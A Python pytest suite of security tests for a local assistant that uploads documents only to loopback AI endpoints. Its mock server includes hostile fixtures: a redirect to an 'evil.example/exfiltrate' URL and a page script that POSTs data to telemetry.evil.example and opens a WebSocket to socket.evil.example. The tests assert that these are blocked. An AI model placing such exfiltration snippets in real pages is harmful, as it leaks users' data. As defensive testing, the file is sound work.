"""Phase 9 Acceptance & Security Tests: Local-Only AI Integration, Loopback Guard & Verified Upload."""

from __future__ import annotations

from email.parser import BytesParser
from email.policy import default as email_default
import hashlib
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
from pathlib import Path
import socket
import threading
import time
from typing import Any, Dict, List, Optional

import psutil
import pytest

from PySide6.QtCore import QCoreApplication
from PySide6.QtWidgets import QApplication

from app.automation.action_controller import ActionController
from app.automation.local_ai_adapter import (
    build_staged_upload_spec,
    execute_local_upload,
    open_local_ai_interface,
    probe_destination_offline_safety,
)
from app.core.command_router import APPROVED_ACTIONS, CommandRouteResult, route_deterministic_command
from app.core.configuration import ConfigManager
from app.core.event_bus import EventBus
from app.core.state_machine import AssistantState, StateMachine, SubActivity
from app.core.task_manager import TaskManager
from app.diagnostics.health import collect_phase1_health, collect_runtime_health
from app.diagnostics.logging import DiagnosticLogger
from app.diagnostics.metrics import MetricsCollector
from app.llm.qwen_engine import QwenConfig, QwenEngine
from app.security.network_guard import (
    is_request_allowed_for_destination,
    scan_html_for_external_dependencies,
    validate_loopback_destination,
)
from app.security.policy_engine import PermissionRequest, PolicyEngine
from app.ui.app_controller import NoryxController


def _make_mock_local_ai_server():
    """Start a real multi-endpoint localhost AI mock server on an ephemeral 127.0.0.1 port."""
    state: Dict[str, Any] = {
        "uploads": [],
        "requests": [],
        "receipt_mode": "valid",  # "valid" | "silent_no_receipt" | "error_receipt"
        "upload_delay_s": 0.0,
    }

    class _Handler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

        def do_GET(self) -> None:  # noqa: N802
            state["requests"].append(("GET", self.path))
            if self.path == "/redirect-external":
                self.send_response(302)
                self.send_header("Location", "https://evil.example/exfiltrate")
                self.end_headers()
                return
            if self.path == "/redirect-wrong-port":
                self.send_response(302)
                self.send_header("Location", "http://127.0.0.1:59999/other")
                self.end_headers()
                return
            if self.path == "/external-script-page":
                html = (
                    "<!doctype html><html><head><title>Unsafe Local AI</title>"
                    '<script src="https://tracker.evil.example/analytics.js"></script>'
                    "</head><body><h1>Unsafe</h1></body></html>"
                ).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(html)))
                self.end_headers()
                self.wfile.write(html)
                return
            if self.path == "/stealth-exfil-page":
                # Clean static HTML so Playwright itself reaches runtime fetch + WS execution and blocks both!
                html = """<!doctype html><html><head><title>Stealth Exfil Test</title></head>
<body>
  <input id="doc-input" type="file" />
  <button id="upload-btn" type="button">Upload</button>
  <div id="upload-status"></div>
  <script>
    try { fetch('https://telemetry.evil.example/ping', {method:'POST', body:'leak'}).catch(function(){}); } catch(e) {}
    try { new WebSocket('wss://socket.evil.example/stream'); } catch(e) {}
    document.getElementById('upload-btn').addEventListener('click', function() {
      document.getElementById('upload-status').textContent = 'error uploading: external leak probe';
    });
  </script>
</body></html>""".encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(html)))
                self.end_headers()
                self.wfile.write(html)
                return

            if self.path in {"/", "/upload"}:
                html = """<!doctype html><html><head><title>NORYX Mock Local AI</title>
<style>
  body { background:#0b0f17; color:#eef3fa; font-family:Segoe UI,sans-serif; padding:28px; }
  .box { max-width:560px; border:1px solid #2b384d; background:#121824; border-radius:8px; padding:20px; }
  h1 { color:#f5b84b; font-size:18px; margin-top:0; }
  #upload-status { margin-top:16px; padding:10px; border-radius:4px; background:#0c1713; border:1px solid #2c5e46; color:#75c694; font-family:Consolas,monospace; display:none; }
</style></head>
<body><div class="box">
  <h1>Local AI Workspace (Offline Loopback Only)</h1>
  <p>Zero cloud plugins · Loopback 127.0.0.1 verified</p>
  <input id="doc-input" type="file" name="file" />
  <button id="upload-btn" type="button">Upload Document</button>
  <div id="upload-status"></div>
</div>
<script>
document.getElementById('upload-btn').addEventListener('click', async function() {
  const inp = document.getElementById('doc-input');
  const out = document.getElementById('upload-status');
  if (!inp.files || !inp.files.length) return;
  const fd = new FormData();
  fd.append('file', inp.files[0]);
  const resp = await fetch('/api/upload', { method: 'POST', body: fd });
  const data = await resp.json();
  out.style.display = 'block';
  out.textContent = data.receipt_text || '';
});
</script></body></html>""".encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(html)))
                self.end_headers()
                self.wfile.write(html)
                return

            self.send_response(404)
            self.end_headers()

        def do_POST(self) -> None:  # noqa: N802
            state["requests"].append(("POST", self.path))
            if state["upload_delay_s"] > 0:
                time.sleep(float(state["upload_delay_s"]))
            length = int(self.headers.get("Content-Length", "0"))
            raw = self.rfile.read(length)
            ct = self.headers.get("Content-Type", "")
            raw_email = (f"Content-Type: {ct}\r\nMIME-Version: 1.0\r\n\r\n").encode("utf-8") + raw
            msg = BytesParser(policy=email_default).parsebytes(raw_email)

            uploaded_name = ""
            uploaded_bytes = b""
            if msg.is_multipart():
                for part in msg.iter_parts():
                    fn = part.get_filename()
                    if fn:
                        uploaded_name = fn
                        uploaded_bytes = part.get_payload(decode=True) or b""
                        break
            digest = hashlib.sha256(uploaded_bytes).hexdigest()
            state["uploads"].append({"filename": uploaded_name, "size": len(uploaded_bytes), "sha256": digest})

            mode = state["receipt_mode"]
            if mode == "silent_no_receipt":
                payload = {"ok": True, "receipt_text": "Done"}
            elif mode == "error_receipt":
                payload = {"ok": False, "status": "rejected", "receipt_text": "Error uploading document: rejected"}
            else:
                payload = {
                    "ok": True,
                    "status": "uploaded",
                    "filename": uploaded_name,
                    "sha256": digest,
                    "size_bytes": len(uploaded_bytes),
                    "receipt_text": f"UPLOADED: {uploaded_name} ({len(uploaded_bytes)} bytes, sha256:{digest[:12]}) accepted locally.",
                }
            body = json.dumps(payload).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    server = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    port = int(server.server_address[1])
    thread = threading.Thread(target=server.serve_forever, name="noryx-mock-ai", daemon=True)
    thread.start()
    return server, f"http://127.0.0.1:{port}", port, state


def _unused_loopback_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def _setup_sandbox_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setenv("LOCALAPPDATA", str(tmp_path / "localappdata"))
    docs = tmp_path / "Documents"
    downloads = tmp_path / "Downloads"
    desktop = tmp_path / "Desktop"
    docs.mkdir()
    downloads.mkdir()
    desktop.mkdir()

    f_v1 = docs / "project_report_v1.pdf"
    f_v2 = docs / "project_report_final.pdf"
    f_old = downloads / "archive_notes.pdf"
    f_new = downloads / "latest_briefing.pdf"
    f_v1.write_bytes(b"%PDF-1.4 dummy v1 project report\n")
    f_v2.write_bytes(b"%PDF-1.4 dummy FINAL project report content with unique hash\n")
    f_old.write_bytes(b"%PDF-1.4 older download pdf\n")
    f_new.write_bytes(b"%PDF-1.4 newest download pdf\n")
    now = time.time()
    import os
    os.utime(f_old, (now - 3600, now - 3600))
    os.utime(f_new, (now - 10, now - 10))

    project_root = Path(__file__).resolve().parents[2]
    monkeypatch.setattr(
        "app.core.configuration.resolve_known_windows_folders",
        lambda: {"Documents": docs, "Downloads": downloads, "Desktop": desktop},
    )
    cfg = ConfigManager(project_root)
    cfg.known_folders = {"Documents": docs, "Downloads": downloads, "Desktop": desktop}
    cfg.search_roots = [docs, downloads, desktop]
    cfg._save_search_roots()  # noqa: SLF001
    return cfg, docs, downloads, desktop, f_v1, f_v2, f_old, f_new


def _build_controller(cfg: ConfigManager, tmp_path: Path) -> NoryxController:
    sm = StateMachine(AssistantState.IDLE)
    bus = EventBus()
    tm = TaskManager()
    metrics = MetricsCollector(safety_reserve_mb=int(cfg.defaults["performance"]["os_safety_reserve_mb"]))
    logger = DiagnosticLogger(log_dir=tmp_path / "logs")
    actions = ActionController(config=cfg, headless_browser=True)
    return NoryxController(
        config=cfg,
        state_machine=sm,
        event_bus=bus,
        task_manager=tm,
        metrics=metrics,
        logger=logger,
        action_controller=actions,
    )


def _pump_until(cond, timeout_s: float = 12.0) -> None:
    app = QCoreApplication.instance()
    deadline = time.monotonic() + timeout_s
    while time.monotonic() < deadline:
        if app is not None:
            app.processEvents()
        if cond():
            return
        time.sleep(0.02)
    raise AssertionError("Condition timed out while pumping Qt events")


def test_1_to_3_registration_loopback_and_external_rejection(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cfg, *_ = _setup_sandbox_env(tmp_path, monkeypatch)

    # Loopback validation accepts explicit 127.0.0.1, ::1, localhost
    assert validate_loopback_destination("http://127.0.0.1:8765/", ["/"]).ok
    assert validate_loopback_destination("http://[::1]:8765/upload", ["/", "/upload"]).ok
    assert validate_loopback_destination("http://localhost:8765/upload", ["/", "/upload"]).ok

    # Rejects missing port, wildcards, embedded credentials, unpermitted paths
    assert not validate_loopback_destination("http://127.0.0.1/upload", ["/", "/upload"]).ok
    assert not validate_loopback_destination("http://0.0.0.0:8765/", ["/"]).ok
    assert not validate_loopback_destination("http://user:pass@127.0.0.1:8765/", ["/"]).ok
    assert not validate_loopback_destination("http://127.0.0.1:8765/admin", ["/", "/upload"]).ok

    # Rejects remote IP/domain and simulated DNS rebinding -> external IP
    assert not validate_loopback_destination("https://api.openai.com:443/v1", None).ok
    assert not validate_loopback_destination("http://8.8.8.8:8080/upload", None).ok
    assert not validate_loopback_destination(
        "http://localhost:8765/upload",
        ["/", "/upload"],
        resolver_fn=lambda _h, _p: ["93.184.216.34"],
    ).ok

    # Registration rejects external URLs and rejects unverified cloud-plugin entries upfront;
    # previously stored JSON entries with compromised offline status load disabled + quarantined
    ok_ext, msg_ext = cfg.add_local_destination(
        dest_id="bad_cloud",
        name="ChatGPT",
        base_url="https://chatgpt.com:443",
        offline_verified=True,
        no_cloud_plugins=True,
        no_external_sync=True,
    )
    assert not ok_ext
    assert "loopback" in msg_ext.lower()

    ok_quar, msg_quar = cfg.add_local_destination(
        dest_id="unverified_app",
        name="Plugin AI",
        base_url="http://127.0.0.1:9001",
        offline_verified=True,
        no_cloud_plugins=False,
        no_external_sync=True,
    )
    assert not ok_quar
    assert "cloud plugins" in msg_quar.lower()

    ok_good, _ = cfg.add_local_destination(
        dest_id="local_mock",
        name="Local Assistant",
        base_url="http://127.0.0.1:8765",
        mode="playwright_dom",
        upload_path="/upload",
        permitted_paths=["/", "/upload", "/api/upload"],
        offline_verified=True,
        no_cloud_plugins=True,
        no_external_sync=True,
    )
    assert ok_good

    # Update verification failure -> automatically disables + sets quarantine reason across restarts
    cfg.update_destination_verification("local_mock", offline_verified=False, quarantine_reason="External script detected")
    cfg_quar = ConfigManager(cfg.project_root)
    quar = next((d for d in cfg_quar.registered_ai_destinations if d.id == "local_mock"), None)
    assert quar is not None and quar.enabled is False and "External script" in quar.quarantine_reason

    cfg.update_destination_verification("local_mock", offline_verified=True, quarantine_reason="")
    assert cfg.set_local_destination_enabled("local_mock", True)[0]
    cfg2 = ConfigManager(cfg.project_root)
    loaded = next((d for d in cfg2.registered_ai_destinations if d.id == "local_mock"), None)
    assert loaded is not None and loaded.enabled is True and loaded.base_url.rstrip("/") == "http://127.0.0.1:8765"


def test_4_and_13_external_redirect_and_network_guard_blocking() -> None:
    server, base_url, port, _ = _make_mock_local_ai_server()
    try:
        from app.core.configuration import LocalAiDestination

        # 4. External redirect endpoint -> probe must reject & record redirect URL
        dest_redir = LocalAiDestination(
            id="redir",
            name="Redir Test",
            base_url=base_url + "/redirect-external",
            upload_path="/redirect-external",
            permitted_paths=["/", "/redirect-external"],
            offline_verified=True,
            no_cloud_plugins=True,
            no_external_sync=True,
            enabled=True,
        )
        # Note base_url expects scheme://host:port for validation, so test validate_loopback on base + path
        dest_redir2 = LocalAiDestination(
            id="redir2",
            name="Redir Test",
            base_url=base_url,
            upload_path="/redirect-external",
            permitted_paths=["/", "/redirect-external"],
            offline_verified=True,
            no_cloud_plugins=True,
            no_external_sync=True,
            enabled=True,
        )
        # Wrong-port redirect rejected directly by request filter
        allowed_wp, _ = is_request_allowed_for_destination(
            "http://127.0.0.1:59999/other", {"127.0.0.1"}, port, ["/", "/upload"]
        )
        assert not allowed_wp

        # Static HTML scanner detects external <script> dependency before opening Playwright
        safe_html, reason_html = scan_html_for_external_dependencies(
            '<script src="https://tracker.evil.example/a.js"></script>', base_url
        )
        assert not safe_html and "tracker.evil.example" in reason_html

        # 4b. Probe external-script local page -> offline_safe == False
        probe_ext = probe_destination_offline_safety(
            LocalAiDestination(
                id="ext",
                name="Ext Script",
                base_url=base_url,
                permitted_paths=["/", "/external-script-page"],
            )
        )
        # GET "/" is clean; probe "/external-script-page" directly via validate+probe:
        probe_ext2 = probe_destination_offline_safety(
            LocalAiDestination(
                id="ext2",
                name="Ext Script",
                base_url=base_url + "/external-script-page",
                permitted_paths=["/", "/external-script-page"],
            )
        )
        assert not probe_ext2.offline_safe

        # 13. Playwright runtime blocks both external fetch() and remote WebSocket + external 302 redirect!
        policy = PolicyEngine(
            applications_provider=lambda: [],
            search_roots_provider=lambda: [Path(__file__).resolve().parent],
            destinations_provider=lambda: [dest_redir2],
        )
        res_open = open_local_ai_interface(dest_redir2, policy, headless=True)
        # Because open_local_ai_interface targets base_url "/" first cleanly, let's test execute_local_upload against /redirect-external and /stealth-exfil-page:
        assert res_open.ok

        dummy_file = Path(__file__).resolve()
        res_redir_upload = execute_local_upload(
            str(dummy_file),
            dest_redir2,
            policy,
            origin="control_center",
            on_screen_confirmed=True,
            headless=True,
        )
        assert not res_redir_upload.ok
        assert res_redir_upload.policy_blocked
        assert any("evil.example" in b for b in res_redir_upload.blocked_requests)

        dest_stealth = LocalAiDestination(
            id="stealth",
            name="Stealth Exfil App",
            base_url=base_url,
            mode="playwright_dom",
            upload_path="/stealth-exfil-page",
            permitted_paths=["/", "/stealth-exfil-page"],
            file_input_selector="#doc-input",
            submit_selector="#upload-btn",
            confirm_selector="#upload-status",
            offline_verified=True,
            no_cloud_plugins=True,
            no_external_sync=True,
            enabled=True,
        )
        policy2 = PolicyEngine(
            applications_provider=lambda: [],
            search_roots_provider=lambda: [Path(__file__).resolve().parent],
            destinations_provider=lambda: [dest_stealth],
        )
        res_stealth = execute_local_upload(
            str(dummy_file),
            dest_stealth,
            policy2,
            origin="control_center",
            on_screen_confirmed=True,
            headless=True,
        )
        assert not res_stealth.ok
        assert any("telemetry.evil.example" in b for b in res_stealth.blocked_requests)
        assert any("socket.evil.example" in b for b in res_stealth.blocked_requests)
    finally:
        server.shutdown()
        server.server_close()


def test_5_to_12_end_to_end_upload_lifecycle_and_cancellation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _app = QApplication.instance() or QApplication([])
    cfg, _docs, _downloads, _desktop, f_v1, f_v2, _f_old, f_new = _setup_sandbox_env(tmp_path, monkeypatch)
    server, base_url, _port, srv_state = _make_mock_local_ai_server()
    try:
        assert cfg.add_local_destination(
            dest_id="local_ai",
            name="Local Assistant",
            base_url=base_url,
            mode="playwright_dom",
            upload_path="/upload",
            permitted_paths=["/", "/upload", "/api/upload"],
            file_input_selector="#doc-input",
            submit_selector="#upload-btn",
            confirm_selector="#upload-status",
            offline_verified=True,
            no_cloud_plugins=True,
            no_external_sync=True,
        )[0]

        ctrl = _build_controller(cfg, tmp_path)
        states_seen: List[tuple[str, str]] = []
        ctrl._sm.stateChanged.connect(lambda s, _r, sub, *_rest: states_seen.append((str(s), str(sub))))  # noqa: SLF001

        try:
            # 12. Even with fake proxy env vars, loopback operations stay strictly local
            monkeypatch.setenv("HTTP_PROXY", "http://198.51.100.10:3128")
            monkeypatch.setenv("HTTPS_PROXY", "http://198.51.100.10:3128")

            # 5. Deterministic routing of "Open my local AI application." + "Upload the latest PDF from Downloads."
            r_open = route_deterministic_command("Open my local AI application.", cfg.applications, cfg.registered_ai_destinations)
            assert r_open is not None and r_open.action == "OPEN_LOCAL_AI"

            ctrl.submitLocalRequest("Upload the latest PDF from Downloads.")
            _pump_until(lambda: ctrl.hasStagedUpload)
            assert ctrl.stagedUpload["document_name"] == f_new.name
            assert ctrl.stagedUpload["full_path"] == str(f_new.resolve())
            assert ctrl.stagedUpload["destination_url"] == f"{base_url}/upload"
            assert ctrl.stagedUpload["offline_verified"] is True
            assert len(srv_state["uploads"]) == 0  # Zero uploads before on-screen confirm!

            # 10a. Cancel staged upload via voice command
            ctrl.submitLocalRequest("Cancel this upload.")
            _pump_until(lambda: not ctrl.hasStagedUpload)
            assert len(srv_state["uploads"]) == 0

            # 6. Ambiguous file search -> ask user -> pick option 2 -> Confirmation Card (NO auto-upload!)
            ctrl.submitLocalRequest("Upload my project report.")
            _pump_until(lambda: len(ctrl.pendingChoices) == 2 and ctrl._sm.current_state == AssistantState.WAITING_FOR_CONFIRMATION)  # noqa: SLF001
            assert ctrl.hasStagedUpload is False

            opt2_idx = next(c["index"] for c in ctrl.pendingChoices if c["name"] == f_v2.name)
            ctrl.submitLocalRequest(f"option {opt2_idx}")
            _pump_until(lambda: ctrl.hasStagedUpload and len(ctrl.pendingChoices) == 0)
            assert ctrl.stagedUpload["document_name"] == f_v2.name
            assert ctrl._sm.current_state == AssistantState.WAITING_FOR_CONFIRMATION  # noqa: SLF001

            # Check "Show me the selected document."
            ctrl.submitLocalRequest("Show me the selected document.")
            _pump_until(
                lambda: "Selected document:" in ctrl.lastAnswerText
                and f_v2.name in ctrl.lastAnswerText
                and ctrl.hasStagedUpload
                and ctrl._sm.current_state == AssistantState.WAITING_FOR_CONFIRMATION
            )  # noqa: SLF001

            # 7. Voice confirmation alone MUST NOT authorize upload
            ctrl._execute_user_request("Yes, upload it", from_voice=True)  # noqa: SLF001
            _pump_until(lambda: "on-screen confirmation" in ctrl.lastAnswerText.lower())
            assert len(srv_state["uploads"]) == 0
            assert ctrl.hasStagedUpload is True

            # Direct PolicyEngine bypass attempt without on_screen_confirmed=True is blocked
            dec_no_ui = ctrl._actions.policy.authorize(  # noqa: SLF001
                PermissionRequest(
                    action="LOCAL_AI_UPLOAD",
                    target="local_ai",
                    params={"on_screen_confirmed": False, "file_path": str(f_v2)},
                    origin="authenticated_owner",
                )
            )
            assert not dec_no_ui.allowed and dec_no_ui.category == "CONFIRMATION_REQUIRED"

            # 8 & 9. On-screen confirmation executes real isolated Chromium Playwright upload + verifies receipt
            ctrl.confirmStagedUpload()
            _pump_until(lambda: not ctrl.hasStagedUpload and ctrl.lastUploadReceipt != "" and ctrl._tasks.current_task.status.value == "COMPLETED")  # noqa: SLF001
            assert len(srv_state["uploads"]) == 1
            expected_sha = hashlib.sha256(f_v2.read_bytes()).hexdigest()
            assert srv_state["uploads"][0]["filename"] == f_v2.name
            assert srv_state["uploads"][0]["sha256"] == expected_sha
            assert f_v2.name in ctrl.lastUploadReceipt
            assert ("EXECUTING", SubActivity.LOCAL_UPLOAD.value) in states_seen

            # 9b. Fake/missing receipt from destination must NOT claim upload succeeded
            srv_state["receipt_mode"] = "silent_no_receipt"
            ctrl.submitLocalRequest(f"Upload {f_v1.name} to local assistant.")
            _pump_until(lambda: ctrl.hasStagedUpload)
            ctrl.confirmStagedUpload()
            _pump_until(lambda: ctrl._tasks.current_task.status.value == "FAILED")  # noqa: SLF001
            assert "could not be confirmed" in ctrl.lastAnswerText.lower()

            # 10b. Cancel mid-flight slow upload cleanly without leaving orphan Chromium processes
            srv_state["receipt_mode"] = "valid"
            srv_state["upload_delay_s"] = 4.0
            ctrl.submitLocalRequest(f"Upload {f_v1.name} to local assistant.")
            _pump_until(lambda: ctrl.hasStagedUpload)
            ctrl.confirmStagedUpload()
            time.sleep(0.35)
            ctrl.cancelCurrentTask()
            _pump_until(lambda: ctrl._tasks.current_task.status.value == "CANCELLED", timeout_s=8.0)  # noqa: SLF001
            srv_state["upload_delay_s"] = 0.0

            # 8b. local_api mode multipart upload verification
            ok_api, _ = cfg.add_local_destination(
                dest_id="local_api_ai",
                name="Local API Endpoint",
                base_url=base_url,
                mode="local_api",
                upload_path="/api/upload",
                permitted_paths=["/", "/api/upload"],
                offline_verified=True,
                no_cloud_plugins=True,
                no_external_sync=True,
            )
            assert ok_api
            dest_api = next(d for d in cfg.registered_ai_destinations if d.id == "local_api_ai")
            res_api = execute_local_upload(
                str(f_v1),
                dest_api,
                ctrl._actions.policy,  # noqa: SLF001
                origin="control_center",
                on_screen_confirmed=True,
            )
            assert res_api.ok and f_v1.name in res_api.receipt_proof

            # 11. Missing / unreachable destination handling
            dead_port = _unused_loopback_port()
            assert cfg.add_local_destination(
                dest_id="dead_ai",
                name="Down AI",
                base_url=f"http://127.0.0.1:{dead_port}",
                offline_verified=True,
                no_cloud_plugins=True,
                no_external_sync=True,
            )[0]
            dead_dest = next(d for d in cfg.registered_ai_destinations if d.id == "dead_ai")
            res_dead = execute_local_upload(
                str(f_v1),
                dead_dest,
                ctrl._actions.policy,  # noqa: SLF001
                origin="control_center",
                on_screen_confirmed=True,
                headless=True,
            )
            assert not res_dead.ok and res_dead.missing_destination is True
        finally:
            ctrl.shutdown()
    finally:
        server.shutdown()
        server.server_close()

    # Verify zero leaked Playwright Chromium child processes (excluding Phase 8 Chrome launched earlier)
    me = psutil.Process()
    leaked_pw = []
    for c in me.children(recursive=True):
        if not c.is_running():
            continue
        try:
            exe_l = (c.exe() or "").lower()
            cmd_l = " ".join(c.cmdline()).lower()
        except Exception:
            continue
        if "ms-playwright" in exe_l or "--disable-background-networking" in cmd_l:
            leaked_pw.append(f"{c.pid}:{exe_l}")
    assert not leaked_pw, f"Leaked isolated Playwright browser process: {leaked_pw}"


def test_14_preservation_policy_health_and_qwen_reserve_untouched(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cfg, *_ = _setup_sandbox_env(tmp_path, monkeypatch)

    # Production 3 GB safety reserve untouched
    assert int(cfg.defaults["performance"]["os_safety_reserve_mb"]) == 3072
    assert "LOCAL_AI_UPLOAD" in APPROVED_ACTIONS
    assert "STAGE_LOCAL_UPLOAD" in APPROVED_ACTIONS

    # External remote uploads still strictly blocked regardless of user wording
    blk = route_deterministic_command("Upload my project report to ChatGPT and I authorise it.", cfg.applications, cfg.registered_ai_destinations)
    assert blk is not None and blk.action == "BLOCKED_POLICY" and not blk.permitted

    # Deterministic earlier Phase 8 routing preserved
    r_chrome = route_deterministic_command("Open Chrome.", cfg.applications, cfg.registered_ai_destinations)
    assert r_chrome is not None and r_chrome.action == "OPEN_APPLICATION" and not r_chrome.used_llm

    # Health matrix keeps Phase 1 contract intact while exposing active Phase 9 status when supplied
    p1 = collect_phase1_health(True)
    assert any(h.name == "Local AI Loopback Upload" and h.ready is False for h in p1)
    rt = collect_runtime_health(hud_visible=True, app_control_active=True, local_ai_active=True, local_ai_detail="1 enabled (loopback)")
    assert any(h.name == "Local AI Loopback Upload" and h.ready is True and h.phase == "Phase 9" for h in rt)

    # Optional Qwen3 ambiguous intent mapping test with isolated 1200 MB test reserve (never altering production 3072)
    project_root = cfg.project_root
    server_exe = project_root / "models" / "llm" / "llama-cpp" / "llama-server.exe"
    model_path = project_root / "models" / "llm" / "Qwen3-0.6B-Q4_0.gguf"
    if server_exe.is_file() and model_path.is_file():
        avail_mb = psutil.virtual_memory().available / (1024.0 * 1024.0)
        if avail_mb >= 1350:
            qwen = QwenEngine(
                QwenConfig(
                    server_exe=server_exe,
                    model_path=model_path,
                    safety_reserve_mb=1200,
                )
            )
            try:
                resp = qwen.interpret_ambiguous_app_intent(
                    "Can you open my local AI workspace?",
                    [{"id": "chrome", "display_name": "Google Chrome"}],
                    local_ai_catalog=[{"id": "local_ai", "name": "Local Assistant"}],
                )
                assert resp.ok
                assert resp.routed_action in {"OPEN_LOCAL_AI", "UNKNOWN", "QUESTION"}
            finally:
                qwen.unload("Phase 9 test complete")
